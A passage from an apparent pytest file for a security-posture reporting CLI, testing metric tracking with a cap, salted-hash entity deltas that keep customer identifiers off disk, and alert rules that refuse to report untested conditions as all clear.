                                      "type": "String", "purpose": "", "queryable": True}])
    m._FIELD_MAP["asset"]["All_Vulns_SmartLabel"] = "String"
    rec, problem = add(name="all-vulns", smart_label="All Vulns")
    check("a non-Binary SmartLabel saves", problem, None)
    bodies.clear()
    m.measure_metric(rec)
    check("...and is counted with `exists`, never `== null`",
          bodies[0]["query"][0][0]["operator"], "exists")
    check("...which is what a Binary label does NOT use",
          m.metric_query({"name": "x", "smartLabel": "Crown Jewels", "table": "asset"})[0]
          ["query"][0][0]["operator"], "==")
    m.save_metrics([x for x in m.load_metrics() if x["name"] != "all-vulns"])
    rec, problem = add(name="ghost", smart_label="No Such Label")
    check("a SmartLabel that doesn't exist is refused at add time", rec, None)
    check("...saying it may have been renamed", "renamed or removed" in problem, True)

    # --- re-validation on READ: a vanished field is unavailable, never 0 ----------------------
    kev = next(x for x in m.load_metrics() if x["name"] == "kev-exposed")
    monkeypatch.setattr(m, "_FIELD_MAP",
                        {"asset": {k: v for k, v in ASSET_FIELDS.items() if k != "Has_KEV"},
                         "user": dict(USER_FIELDS)})
    bodies.clear()
    got = m.measure_metric(kev)
    check("a metric whose field vanished is not resolved", got["ok"], False)
    check("...is NEVER counted as zero", got["count"], None)
    check("...costs no API call", len(bodies), 0)
    check("...and says which field went missing", "'Has_KEV'" in got["error"], True)
    # An API failure is the same disposition: unavailable, not zero.
    monkeypatch.setattr(m, "_FIELD_MAP", {"asset": dict(ASSET_FIELDS), "user": dict(USER_FIELDS)})
    monkeypatch.setattr(m, "call", lambda *a, **k: (_ for _ in ()).throw(RuntimeError("HTTP 403: Forbidden")))
    got = m.measure_metric(kev)
    check("a metric whose query is forbidden is unavailable", (got["ok"], got["count"]), (False, None))
    check("...with the status kept", "403" in got["error"], True)
    monkeypatch.setattr(m, "call", fake_call)

    # --- `metrics list` names what no longer resolves ----------------------------------------
    monkeypatch.setattr(m, "_FIELD_MAP",
                        {"asset": {k: v for k, v in ASSET_FIELDS.items() if k != "Has_KEV"},
                         "user": dict(USER_FIELDS)})
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_metrics(argparse.Namespace(metrics_cmd="list"))
    lst = json.loads(buf.getvalue())
    check("list reports the tracked count against the cap", (lst["tracked"], lst["cap"]), (2, 20))
    check("...and names what stopped resolving", lst["notResolving"], ["kev-exposed"])
    check("...promising unavailable rather than 0", "rather than as 0" in lst["note"], True)
    check("...while a still-good metric is marked resolving",
          next(r for r in lst["metrics"] if r["name"] == "crown-jewels")["resolves"], True)
    monkeypatch.setattr(m, "_FIELD_MAP", {"asset": dict(ASSET_FIELDS), "user": dict(USER_FIELDS)})

    # --- the 20-metric cap refuses; it never evicts ------------------------------------------
    for i in range(18):
        _, problem = add(name="filler%d" % i, where=["Risk_Score >= Float %d" % (i + 1)])
        check("filler %d saved" % i, problem, None) if problem else None
    check("at the cap, exactly 20 are tracked", len(m.load_metrics()), 20)
    rec, problem = add(name="twenty-first", where=["Risk_Score >= Float 999"])
    check("the 21st metric is refused", rec, None)
    check("...saying the cap is reached", "cap is reached" in problem, True)
    check("...promising nothing was evicted", "Nothing was evicted" in problem, True)
    check("...listing what is tracked so a human can choose", "kev-exposed" in problem, True)
    check("...and the 20 on disk are untouched", len(m.load_metrics()), 20)
    # Replacing an existing name is not blocked by the cap -- it is not a 21st metric.
    rec, problem = add(name="kev-exposed", label="Renamed", where=["Has_KEV == Binary true"])
    check("redefining an existing metric works at the cap", problem, None)
    check("...without growing the list", len(m.load_metrics()), 20)
    check("...and takes the new label",
          next(x for x in m.load_metrics() if x["name"] == "kev-exposed")["label"], "Renamed")

    # --- rm keeps captured history ------------------------------------------------------------
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_metrics(argparse.Namespace(metrics_cmd="rm", name="filler0"))
    rm = json.loads(buf.getvalue())
    check("rm removes one", (rm["removed"], rm["tracked"]), ("filler0", 19))
    check("...and says history is kept", "History already captured" in rm["note"], True)

    # --- snapshots capture metrics at one call each -------------------------------------------
    for x in list(m.load_metrics()):
        if x["name"] not in ("kev-exposed", "crown-jewels"):
            m.save_metrics([y for y in m.load_metrics() if y["name"] != x["name"]])
    check("trimmed back to two metrics", len(m.load_metrics()), 2)
    monkeypatch.setattr(m, "build_digest", lambda *a, **k: _snap_digest())
    bodies.clear()
    info = m.take_snapshot()
    check("a snapshot captures both metrics", info["metricsCaptured"], 2)
    check("...at one API call each", len(bodies), 2)
    recs, _ = m.load_snapshots()
    check("...writing them into the record", len(recs[-1]["metrics"]), 2)
    check("...with counts", recs[-1]["metrics"][0]["count"], 458)
    # A broken metric is named in the snapshot report AND the record, never silently 0.
    monkeypatch.setattr(m, "_FIELD_MAP",
                        {"asset": {k: v for k, v in ASSET_FIELDS.items() if k != "Has_KEV"},
                         "user": dict(USER_FIELDS)})
    info = m.take_snapshot()
    check("a broken metric is reported by the snapshot",
          [u["metric"] for u in info["metricsUnresolved"]], ["kev-exposed"])
    check("...and only the good one counts as captured", info["metricsCaptured"], 1)
    recs, _ = m.load_snapshots()
    bad = next(x for x in recs[-1]["metrics"] if x["name"] == "kev-exposed")
    check("...recorded ok: false in history, not count: 0", (bad["ok"], bad["count"]),
          (False, None))
    check("...and named in sectionsUnavailable",
          [s["section"] for s in recs[-1]["sectionsUnavailable"]], ["metrics"])
    monkeypatch.setattr(m, "_FIELD_MAP", {"asset": dict(ASSET_FIELDS), "user": dict(USER_FIELDS)})
    # --no-metrics skips them entirely.
    bodies.clear()
    info = m.take_snapshot(with_metrics=False)
    check("--no-metrics captures none", (info["metricCalls"], len(bodies)), (0, 0))
    check("...and writes no metrics key", "metrics" in m.load_snapshots()[0][-1], False)

    # --- the question-to-metric loop -----------------------------------------------------------
    # An untracked metric: notTracked, a baseline, a registration, and NEVER a zero delta.
    m.save_metrics([])
    out = {"notTracked": [{"metric": "kev-exposed", "reason": "not captured in either snapshot"}],
           "changes": [{"kind": "total", "name": "assets", "from": 1, "to": 2,
                        "change": 1, "percentChange": 100.0}]}
    m.resolve_not_tracked(out, "kev-exposed", label="KEV-exposed assets", table="asset",
                          where=["Has_KEV == Binary true"])
    nt = out["notTracked"][0]
    check("an untracked metric registers itself", nt["registered"]["name"], "kev-exposed")
    check("...reporting the implicit config write", "wrote to the user's config" in nt["registeredNote"], True)
    check("...and is now on disk", [x["name"] for x in m.load_metrics()], ["kev-exposed"])
    check("...answered with today's value as a baseline", nt["baseline"]["count"], 458)
    check("...labelled a baseline, not a trend", "not a trend" in nt["baselineNote"], True)
    check("...and no metric delta was invented",
          [r for r in out["changes"] if r["kind"] == "metric"], [])
    check("...nor a zero anywhere in the entry", ("0%" in json.dumps(nt)) or (nt.get("change") == 0), False)

    # A derived metric that fails validation is NOT written -- an unanswerable question must not
    # leave a permanently broken metric behind.
    m.save_metrics([])
    out = {"notTracked": [{"metric": "typo-metric", "reason": "not captured"}]}
    m.resolve_not_tracked(out, "typo-metric", where=["Hs_KEV == Binary true"])
    nt = out["notTracked"][0]
    check("an invalid derived metric is refused", nt["registered"], False)
    check("...naming the closest field", "'Has_KEV'" in nt["registrationRefused"], True)
    check("...and leaves nothing broken on disk", m.load_metrics(), [])
    check("...and offers no baseline it cannot measure", "baseline" in nt, False)

    # A metric defined but not yet snapshotted: baseline available, no registration needed.
    add(name="already-defined", where=["Has_KEV == Binary true"])
    out = {"notTracked": [{"metric": "already-defined", "reason": "not captured"}]}
    m.resolve_not_tracked(out, "already-defined")
    check("a defined-but-unsnapshotted metric still gets a baseline",
          out["notTracked"][0]["baseline"]["count"], 458)
    check("...and is not re-registered", "registered" in out["notTracked"][0], False)

    # At the cap, auto-registration is REFUSED rather than evicting an existing metric.
    m.save_metrics([{"name": "m%d" % i, "label": "m%d" % i, "table": "asset",
                     "where": ["Risk_Score >= Float %d" % (i + 1)]} for i in range(20)])
    out = {"notTracked": [{"metric": "one-too-many", "reason": "not captured"}]}
    m.resolve_not_tracked(out, "one-too-many", where=["Has_KEV == Binary true"])
    nt = out["notTracked"][0]
    check("at the cap, auto-registration is refused", nt["registered"], False)
    check("...saying the cap is reached", "cap is reached" in nt["registrationRefused"], True)
    check("...rather than evicting one", len(m.load_metrics()), 20)
    check("...and listing the tracked names so a human can pick",
          "m0" in nt["registrationRefused"], True)

    # The loop must fire even when history is ALSO insufficient -- which is the common case, not an
    # edge one. Someone asks for a trend early, when there is little history and the metric was never
    # defined; answering only "come back later" would leave the list just as empty next month.
    m.save_metrics([])
    t = m.compute_trend([_snap("2026-08-05")], metric="kev-exposed")
    check("insufficient history still reports the requested metric as untracked",
          t["notTracked"][0]["metric"], "kev-exposed")
    m.resolve_not_tracked(t, "kev-exposed", where=["Has_KEV == Binary true"])
    check("...so it still registers", t["notTracked"][0]["registered"]["name"], "kev-exposed")
    check("...and still returns a baseline", t["notTracked"][0]["baseline"]["count"], 458)
    check("...while insufficientHistory still stands", t["insufficientHistory"], True)
    check("...with no changes fabricated", t["changes"], [])
    # A metric that IS in the history is not re-reported as untracked on that path.
    t = m.compute_trend([_snap("2026-08-05", metrics=[{"name": "kev-exposed", "count": 5, "ok": True}])],
                        metric="kev-exposed")
    check("a captured metric is not called untracked just because history is short",
          "notTracked" in t, False)

    # A metric that resolved-and-failed is a different report; the loop must not overwrite it.
    out = {"notTracked": [{"metric": "kev-exposed", "unavailableAt": ["to"],
                           "reason": "did not resolve"}]}
    m.resolve_not_tracked(out, "kev-exposed", where=["Has_KEV == Binary true"])
    check("an unavailable metric is not treated as untracked",
          "baseline" in out["notTracked"][0], False)

    # --- end to end through the CLI -----------------------------------------------------------
    m.save_metrics([])
    monkeypatch.setattr(m, "load_snapshots",
                        lambda *a, **k: ([_snap("2026-07-01", assets=33000), _snap("2026-08-05")], []))
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_trend(argparse.Namespace(
            since=None, metric="kev-exposed", table=None, by=None, format=None, out=None,
            derive_where=["Has_KEV == Binary true"], derive_smart_label=None,
            derive_label="KEV-exposed assets", derive_table="asset"))
    d = json.loads(buf.getvalue())
    nt = d["notTracked"][0]
    check("trend --metric with a definition registers it", nt["registered"]["name"], "kev-exposed")
    check("...and answers with a baseline", nt["baseline"]["count"], 458)
    check("...while still computing the trends it CAN", len(d["changes"]) > 0, True)
    check("...and emitting no metric row", [r for r in d["changes"] if r["kind"] == "metric"], [])
    check("...with the never-render-as-zero rule in the envelope",
          "unanswerable" in d["notTrackedNote"], True)


CUSTOMER_ASSETS = [{"Asset_Name": "PROD-DB-04", "Risk_Score": 4120},
                   {"Asset_Name": "dana-whitfield-mbp", "Risk_Score": 900},
                   {"Asset_Name": "vpn-gw-lon-02", "Risk_Score": 700}]


def test_entities(m, monkeypatch, tmp_path):
    """Option C, scoped entity deltas (design/trends.md phase 4). Still dormant until phase 5.

    Two things carry this phase. Scope is bounded, because the full inventory is ~343 pages and ~13
    minutes -- about 6x the rate budget. And identity is a salted hash, because a delta only needs
    "same entity across time" and there is no reason to put customer names on disk to get it."""
    import contextlib, io
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "_FIELD_MAP", {"asset": dict(ASSET_FIELDS), "user": dict(USER_FIELDS)})
    monkeypatch.setattr(m, "_LABELS",
                        [{"name": "Crown Jewels", "field": "Crown_Jewels", "table": "asset",
                          "type": "Binary", "purpose": "", "queryable": True},
                         {"name": "All Vulns", "field": "All_Vulns_SmartLabel", "table": "asset",
                          "type": "String", "purpose": "", "queryable": True}])
    m._FIELD_MAP["asset"]["All_Vulns_SmartLabel"] = "String"
    monkeypatch.setattr(m, "build_digest", lambda *a, **k: _snap_digest())
    calls = []

    def fake_top(table, field, n, where=None, select=None):
        calls.append({"table": table, "field": field, "n": n, "where": where, "select": select})
        cols = (select or "").replace(",", " ").split()
        return {"table": table, "field": field, "matchedAtThreshold": 100, "totalInTail": 3,
                "top": [{c: r.get(c) for c in cols} for r in CUSTOMER_ASSETS]}
    monkeypatch.setattr(m, "top_n", fake_top)
    SALT_A, SALT_B = "a" * 64, "b" * 64

    # --- scope is mandatory and bounded ------------------------------------------------------
    spec, problem = m.parse_entity_scope("top500:asset:Risk_Score")
    check("the default scope parses", (spec["kind"], spec["n"], spec["table"]), ("top", 500, "asset"))
    check("...and carries its measured cost", (spec["pages"], spec["estimatedSeconds"]), (5, 11.5))
    spec, problem = m.parse_entity_scope("all")
    check("there is no unbounded scope", spec, None)
    check("...and the refusal states the cost of one", "13 minutes" in problem, True)
    spec, problem = m.parse_entity_scope("top2000:asset:Risk_Score")
    check("a scope above the default is refused", spec, None)
    check("...stating its cost against the default", "20 pages" in problem, True)
    check("...and naming the flag that accepts it", "--allow-large-scope" in problem, True)
    spec, problem = m.parse_entity_scope("top2000:asset:Risk_Score", allow_large=True)
    check("...and allowed behind the flag", spec["n"], 2000)
    spec, problem = m.parse_entity_scope("top9000:asset:Risk_Score", allow_large=True)
    check("above the 5000 ceiling it is refused even with the flag", spec, None)
    check("...naming the ceiling", "5000 ceiling" in problem, True)
    spec, problem = m.parse_entity_scope("label:Crown Jewels:Risk_Score")
    check("a SmartLabel scope resolves through find_label", spec["labelField"], "Crown_Jewels")
    check("...taking the label's own table", spec["table"], "asset")
    check("...bounded by the default, so a small label isn't refused for costing nothing",
          spec["n"], 500)
    check("...and raised to the existing ceiling only behind the flag",
          m.parse_entity_scope("label:Crown Jewels:Risk_Score", allow_large=True)[0]["n"], 5000)
    spec, problem = m.parse_entity_scope("label:No Such Thing:Risk_Score")
    check("an unknown label scope is refused", spec, None)
    check("...pointing at labels --search", "labels --search" in problem, True)

    # --- identity: stable per salt, different across salts, and no names on disk --------------
    spec, _ = m.parse_entity_scope("top500:asset:Risk_Score")
    e1 = m.capture_entities(spec, SALT_A)
    e2 = m.capture_entities(spec, SALT_A)
    check("ids are stable across snapshots for one salt", e1["scores"], e2["scores"])
    check("...and are 16-char hashes, not names",
          all(len(k) == 16 and k.isalnum() for k in e1["scores"]), True)
    e3 = m.capture_entities(spec, SALT_B)
    check("...and differ under another salt", set(e1["scores"]) & set(e3["scores"]), set())
    check("the saltId identifies which salt produced them", e1["saltId"] != e3["saltId"], True)
    check("...and is not the salt itself", SALT_A[:8] in json.dumps(e1), False)
    check("the cutoff score is recorded, since a top-N scope is a window", e1["cutoffScore"], 700.0)
    check("only the identity field and the score are fetched", calls[-1]["select"],
          "Asset_Name,Risk_Score")

    # A SmartLabel scope uses `exists` for a String label, `== true` for Binary -- the same rule a
    # metric follows, because `== null` matches where the label is ABSENT.
    spec, _ = m.parse_entity_scope("label:All Vulns:Risk_Score")
    m.capture_entities(spec, SALT_A)
    check("a String-label scope filters with exists", calls[-1]["where"],
          ["All_Vulns_SmartLabel exists String"])
    spec, _ = m.parse_entity_scope("label:Crown Jewels:Risk_Score")
    m.capture_entities(spec, SALT_A)
    check("...and a Binary-label scope with == true", calls[-1]["where"],
          ["Crown_Jewels == Binary true"])

    # --- THE grep: no customer identifier reaches disk without --with-names ------------------
    spec, _ = m.parse_entity_scope("top500:asset:Risk_Score")
    m.take_snapshot(entities="top500:asset:Risk_Score", salt=SALT_A)
    blob = open(m._snapshots_path(), encoding="utf-8-sig").read()
    for leak in ("PROD-DB-04", "dana-whitfield-mbp", "vpn-gw-lon-02", "Asset_Name", "Owner_Name"):
        check("no %r in the written history" % leak, leak in blob, False)
    check("...and the salt itself is never written", SALT_A in blob, False)
    check("...while the saltId is", m.salt_id(SALT_A) in blob, True)
    recs, _ = m.load_snapshots()
    check("the scope is recorded", recs[-1]["entities"]["scope"], "top500:asset:Risk_Score")
    check("...with three hashed entities", recs[-1]["entities"]["count"], 3)
    check("...marked as not storing names", recs[-1]["entities"]["namesStored"], False)

    # --with-names is an explicit opt-in, warns once, and says so in the record.
    err = io.StringIO()
    with contextlib.redirect_stderr(err):
        info = m.take_snapshot(entities="top500:asset:Risk_Score", with_names=True, salt=SALT_A)
    check("--with-names warns about customer data", "customer data" in err.getvalue(), True)
    check("...naming the permissions.deny protection", "permissions.deny" in err.getvalue(), True)
    check("...and reports that it warned", info["entitiesCaptured"]["privacyWarningShown"], True)
    check("...storing names as asked", info["entitiesCaptured"]["namesStored"], True)
    blob = open(m._snapshots_path(), encoding="utf-8-sig").read()
    check("...so identifiers ARE on disk now", "PROD-DB-04" in blob, True)
    recs, _ = m.load_snapshots()
    check("...with the record saying what it holds", "permissions.deny" in recs[-1]["entities"]["privacyNote"], True)
    err = io.StringIO()
    with contextlib.redirect_stderr(err):
        info = m.take_snapshot(entities="top500:asset:Risk_Score", with_names=True, salt=SALT_A)
    check("the privacy warning is made once, not every run", "customer data" in err.getvalue(), False)
    check("...and not re-reported", "privacyWarningShown" in info["entitiesCaptured"], False)

    # A refused scope is named, not silently skipped.
    info = m.take_snapshot(entities="top9000:asset:Risk_Score", salt=SALT_A)
    check("a refused scope is reported", "5000 ceiling" in info["entitiesUnavailable"], True)
    check("...and no entities key is written", "entities" in m.load_snapshots()[0][-1], False)

    # --- the diff ----------------------------------------------------------------------------
    def ents(scores, scope="top500:asset:Risk_Score", salt=SALT_A, names=False, cutoff=None):
        return {"scope": scope, "table": "asset", "field": "Risk_Score", "count": len(scores),
                "saltId": m.salt_id(salt), "namesStored": names, "requested": 500,
                "matchedAtThreshold": 100, "cutoffScore": cutoff if cutoff is not None
                else (min(scores.values()) if scores else None), "scores": scores}

    a = _snap("2026-07-01"); a["entities"] = ents({"aa": 100.0, "bb": 200.0, "cc": 300.0})
    b = _snap("2026-08-05"); b["entities"] = ents({"bb": 250.0, "cc": 150.0, "dd": 400.0})
    t = m.compute_trend([a, b])
    d = t["entities"]
    check("a comparable scope is diffed", d["comparable"], True)
    check("appeared", d["appeared"], ["dd"])
    check("disappeared", d["disappeared"], ["aa"])
    check("worsened, by how much", [(x["id"], x["change"]) for x in d["worsened"]], [("bb", 50.0)])
    check("improved", [(x["id"], x["change"]) for x in d["improved"]], [("cc", -150.0)])
    check("counts are exact", (d["counts"]["appeared"], d["counts"]["worsened"]), (1, 1))
    check("the score direction is stated, not assumed", "higher" in d["scoreDirection"], True)
    check("...and hashes are flagged as nameable live", "--name-entities" in d["namingNote"], True)
    check("a moving cutoff is called out", d["cutoffMoved"], True)
    check("...explaining disappeared != left the inventory",
          "not the same as leaving the inventory" in d["note"], True)

    # A mismatched saltId REFUSES rather than reporting 100% churn.
    b2 = _snap("2026-08-05"); b2["entities"] = ents({"zz": 100.0}, salt=SALT_B)
    d = m.compute_trend([a, b2])["entities"]
    check("a mismatched salt refuses to diff", (d["comparable"], d["saltMismatch"]), (False, True))
    check("...naming both salt ids", m.salt_id(SALT_B) in d["reason"], True)
    check("...and saying why it would be wrong", "did not happen" in d["reason"], True)
    check("...producing no appeared/disappeared at all", "appeared" in d, False)

    # A different scope, or a different identity kind, is not comparable either.
    b3 = _snap("2026-08-05"); b3["entities"] = ents({"bb": 250.0}, scope="top1000:asset:Risk_Score")
    d = m.compute_trend([a, b3])["entities"]
    check("a different scope is not compared", d["comparable"], False)
    check("...saying the scopes share no cutoff", "share no cutoff" in d["reason"], True)
    b4 = _snap("2026-08-05"); b4["entities"] = ents({"PROD-DB-04": 1.0}, names=True)
    d = m.compute_trend([a, b4])["entities"]
    check("names against hashes is not compared", d["comparable"], False)
    check("...saying they are not the same kind of thing", "same kind of thing" in d["reason"], True)

    # Captured at one end only.
    c = _snap("2026-08-05")
    d = m.compute_trend([a, c])["entities"]
    check("a scope at one end only is not compared", d["comparable"], False)
    check("...naming which end", "the later snapshot" in d["reason"], True)
    check("...and saying it cannot be backfilled", "no way to backfill" in d["reason"], True)

    # Lists are sampled; counts stay exact, and the truncation is stated.
    big_a = _snap("2026-07-01"); big_a["entities"] = ents({"x%d" % i: 1.0 for i in range(60)})
    big_b = _snap("2026-08-05"); big_b["entities"] = ents({"y%d" % i: 1.0 for i in range(60)})
    d = m.compute_trend([big_a, big_b])["entities"]
    check("counts are exact past the sample cap", d["counts"]["appeared"], 60)
    check("...the list is capped", len(d["appeared"]), 25)
    check("...and the truncation is stated", d["listsTruncated"]["appeared"], 60)

    # --- naming the movers happens live, and is never persisted ------------------------------
    a5 = _snap("2026-07-01")
    a5["entities"] = ents({m.hash_entity(SALT_A, "PROD-DB-04"): 100.0,
                           m.hash_entity(SALT_A, "gone-forever"): 50.0})
    b5 = _snap("2026-08-05")
    b5["entities"] = ents({m.hash_entity(SALT_A, "PROD-DB-04"): 400.0,
                           m.hash_entity(SALT_A, "vpn-gw-lon-02"): 60.0})
    t = m.compute_trend([a5, b5])
    monkeypatch.setattr(m, "entity_salt", lambda: SALT_A)
    m.name_entities(t["entities"])
    named = t["entities"]["names"]
    check("a still-present mover is named from the live query",
          named["worsened"][m.hash_entity(SALT_A, "PROD-DB-04")], "PROD-DB-04")
    check("...and the count that could not be named is stated",
          "could not be named" in t["entities"]["namesNote"], True)
    check("...saying the names were not stored", "not stored" in t["entities"]["namesNote"], True)
    blob = open(m._snapshots_path(), encoding="utf-8-sig").read()
    check("naming wrote nothing to the history file", "PROD-DB-04" in blob.split("privacyNote")[0], False)

    # --- the salt survives a stacks switch ---------------------------------------------------
    reg = {"active": "one", "stacks": {
        "one": {"fqdn": "one.example", "api_token": "t1", "entity_salt": SALT_A},
        "two": {"fqdn": "two.example", "api_token": "t2", "entity_salt": SALT_B}}}
    monkeypatch.setattr(m, "CFG_PATH", os.path.join(tmp, "cfg.json"))
    m.mirror_active_to_config(reg)
    check("switching a stack carries its salt into config.json",
          json.load(open(m.CFG_PATH, encoding="utf-8-sig"))["entity_salt"], SALT_A)
    reg["active"] = "two"
    m.mirror_active_to_config(reg)
    check("...and each stack keeps its own",
          json.load(open(m.CFG_PATH, encoding="utf-8-sig"))["entity_salt"], SALT_B)


SKILL_MD = os.path.join(os.path.dirname(HERE), "SKILL.md")


def skill_with(*refs):
    """SKILL.md plus the references it sends the model to for one job, whitespace-normalised.

    Prose that only matters in a minority of sessions (a failed connection, an applied update, a
    stack being switched) lives in references/ behind an imperative pointer, so the always-loaded
    body doesn't carry it. A rule pinned by a guard is still pinned: the guard reads what the model
    has in front of it once it has followed the pointer. test_launch_references holds the other
    half, that SKILL.md still sends it there."""
    refs_dir = os.path.join(os.path.dirname(SKILL_MD), "references")
    parts = [open(SKILL_MD, encoding="utf-8").read()]
    parts += [open(os.path.join(refs_dir, r), encoding="utf-8").read() for r in refs]
    return " ".join(" ".join(parts).split())
# Agent Skills cap `description` at 1024 characters. Over it, the skill does not merely route worse --
# it FAILS TO IMPORT, so the whole skill is silently absent from the user's Claude. Nothing in the repo
# caught that: it is frontmatter, not code, and a merge to main is a live deploy. This grew past the cap
# one capability blurb at a time and shipped broken.
SKILL_DESCRIPTION_MAX = 1024
SKILL_NAME_MAX = 64


def _skill_frontmatter():
    s = open(SKILL_MD, encoding="utf-8").read()
    assert s.startswith("---"), "SKILL.md must open with YAML frontmatter"
    fm = s.split("---")[1]
    out = {}
    mm = re.search(r"^description: >-\n((?:  .*\n)+)", fm, re.M)
    out["description"] = " ".join(l.strip() for l in mm.group(1).strip().splitlines()) if mm else ""
    nn = re.search(r"^name:\s*(.+)$", fm, re.M)
    out["name"] = nn.group(1).strip() if nn else ""
    return out


def test_alerts(m, monkeypatch, tmp_path):
    """Alert rules (MVP, dormant). The three-verdict model is the entire point of this feature.

    A two-state alerting layer reports a rule it could not test as "clear", and alerting is the layer
    people stop watching precisely because it is supposed to watch for them. So the first assertion here
    is the one that matters: a run where nothing could be evaluated must NOT exit 0."""
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    # Rules validate against the tracked metric list, so stub it rather than the whole metrics file.
    monkeypatch.setattr(m, "load_metrics",
                        lambda: [{"name": "kev-exposed", "table": "asset"},
                                 {"name": "kev-critical", "table": "asset"}])
    def mt(name, count=None, ok=True, error=None, label=None):
        r = {"name": name, "ok": ok, "label": label or name}
        if count is not None:
            r["count"] = count
        if error:
            r["error"] = error
        return r

    RULE_COV = {"name": "conn", "condition": "coverage-regressed"}
    RULE_KEV = {"name": "kev", "condition": "above", "metric": "kev-exposed", "value": 1500}

    # --- THE load-bearing test -------------------------------------------------------------------
    # One snapshot: no comparison is possible, so a coverage rule cannot be answered. If this ever
    # returns exit 0, the feature is actively lying to a scheduler and everything else here is moot.
    one = m.compute_trend([_snap("2026-08-05", metrics=[mt("kev-exposed", 1201)])])
    v = m.evaluate_alerts(one, _snap("2026-08-05", metrics=[mt("kev-exposed", 1201)]), [RULE_COV])
    check("a single snapshot cannot answer a coverage rule", len(v["unevaluable"]), 1)
    check("...and it is NOT reported as clear", len(v["clear"]), 0)
    check("...and the run does not exit 0", v["exitCode"] != 0, True)
    check("...it exits with the unevaluable bit", v["exitCode"], m.ALERT_EXIT_UNEVALUABLE)
    check("...saying the rule did not pass",
          "did NOT pass" in v["unevaluable"][0]["note"], True)

    # An empty rule set is the whole-run version of the same failure: nothing was checked, which is
    # not an all-clear. It must not exit 0 and must not render a green headline.
    v = m.evaluate_alerts(one, _snap("2026-08-05"), [])
    check("no rules configured is not an all-clear", v.get("nothingChecked"), True)
    check("...and does not exit 0", v["exitCode"] != 0, True)
    check("...and the headline does not say all clear",
          "all clear" in m.render_alerts(v).lower(), False)
    check("...it says nothing was checked", "nothing checked" in m.render_alerts(v).lower(), True)

    # --- coverage-regressed ----------------------------------------------------------------------
    a = _snap("2026-08-05", failing=("intune",), metrics=[mt("kev-exposed", 1201)])
    b = _snap("2026-08-12", failing=("intune", "checkpoint"), metrics=[mt("kev-exposed", 1198)])
    t = m.compute_trend([a, b])
    v = m.evaluate_alerts(t, b, [RULE_COV])
    check("a connector entering the failing set fires", len(v["firing"]), 1)
    check("...naming it", "checkpoint" in v["firing"][0]["failingAdded"], True)
    check("...and exits with the firing bit", v["exitCode"], m.ALERT_EXIT_FIRING)
    check("...and says what it means for the answers",
          "stale" in v["firing"][0]["message"], True)
    # A connector RESOLVING is not a regression.
    t2 = m.compute_trend([b, _snap("2026-08-19", failing=("intune",),
                                   metrics=[mt("kev-exposed", 1150)])])
    v = m.evaluate_alerts(t2, _snap("2026-08-19", metrics=[mt("kev-exposed", 1150)]), [RULE_COV])
    check("a connector recovering does not fire", len(v["firing"]), 0)
    check("...and is genuinely clear, not unevaluable", len(v["clear"]), 1)
    # degraded is opt-in, because connector churn is normal on a real stack.
    c = _snap("2026-08-12", failing=("intune",), degraded=("tenable", "okta"),
              metrics=[mt("kev-exposed", 1198)])
    t3 = m.compute_trend([a, c])
    check("a new DEGRADED connector does not fire by default",
          len(m.evaluate_alerts(t3, c, [RULE_COV])["firing"]), 0)
    check("...but does with includeDegraded",
          len(m.evaluate_alerts(t3, c, [dict(RULE_COV, includeDegraded=True)])["firing"]), 1)
    # --- the degraded picture rides on EVERY coverage-regressed row ------------------------------
    # Found by replaying this verb day-by-day over real snapshot history: most of the fleet entered the
    # degraded set in one window and the row said "no connector entered the failing set ... and none
    # are failing now". The verdict was right; the row read as an all-clear while a third of the
    # fleet had just degraded. Informational only -- these assertions check the verdict does NOT move.
    many = tuple("conn%02d" % i for i in range(8))
    d0 = _snap("2026-08-05", failing=("intune",), degraded=(), metrics=[mt("kev-exposed", 1201)])
    d1 = _snap("2026-08-06", failing=("intune",), degraded=many, metrics=[mt("kev-exposed", 1198)])
    td = m.compute_trend([d0, d1])
    v = m.evaluate_alerts(td, d1, [RULE_COV])
    check("a fleet-wide degrade does not change the verdict", len(v["clear"]), 1)
    check("...and still does not fire", len(v["firing"]), 0)
    row = v["clear"][0]
    check("...but the row names what entered the degraded set",
          row.get("degradedEntered"), sorted(many))
    check("...and carries the standing degraded count", row.get("stillDegradedCount"), len(many))
    check("...and says so in the message", "DEGRADED" in row["message"], True)
    check("...saying it did not affect the verdict",
          "did not affect the verdict" in row["message"], True)
    # The remainder is DISCLOSED, never silently dropped -- a shortened list that does not say it is
    # shortened misstates the size of the event.
    check("...capping the names with the remainder stated", "and 3 more" in row["message"], True)

    # A rule that opted in already carries `degradedAdded` as the evidence that FIRED it; the same
    # names must not appear twice under two keys meaning two different things.
    v = m.evaluate_alerts(td, d1, [dict(RULE_COV, includeDegraded=True)])
    check("includeDegraded fires on the same movement", len(v["firing"]), 1)
    check("...without duplicating the names", v["firing"][0].get("degradedEntered"), None)
    check("...and the firing row carries the standing count too",
          v["firing"][0].get("stillDegradedCount"), len(many))

    # Connectors LEAVING the degraded set is reported as well -- the mirror window of a flap.
    td2 = m.compute_trend([d1, _snap("2026-08-07", failing=("intune",), degraded=(),
                                     metrics=[mt("kev-exposed", 1195)])])
    row = m.evaluate_alerts(td2, _snap("2026-08-07", failing=("intune",), degraded=()),
                            [RULE_COV])["clear"][0]
    check("connectors leaving the degraded set are reported",
          row.get("degradedLeft"), sorted(many))

    # ...and an UNRECORDED degraded set is unknown, never zero. A snapshot that carries no degraded
    # figures is not saying none are degraded, and "0 degraded in total" would be the reassuring
    # wrong answer this whole verb exists to refuse.
    blind = _snap("2026-08-06", failing=("intune",), degraded=())
    blind["coverage"].pop("degraded")
    blind["coverage"].pop("degradedNames")
    row = m.evaluate_alerts(m.compute_trend([d0, blind]), blind, [RULE_COV])["clear"][0]
    check("an unrecorded degraded set is flagged unknown", row.get("stillDegradedUnknown"), True)
    check("...and is never reported as zero", row.get("stillDegradedCount"), None)
    check("...and the message refuses to claim none are degraded",
          "not a statement that none are degraded" in row["message"], True)

    # Unreadable coverage blocks the trend entirely, so the rule is unevaluable -- not clear.
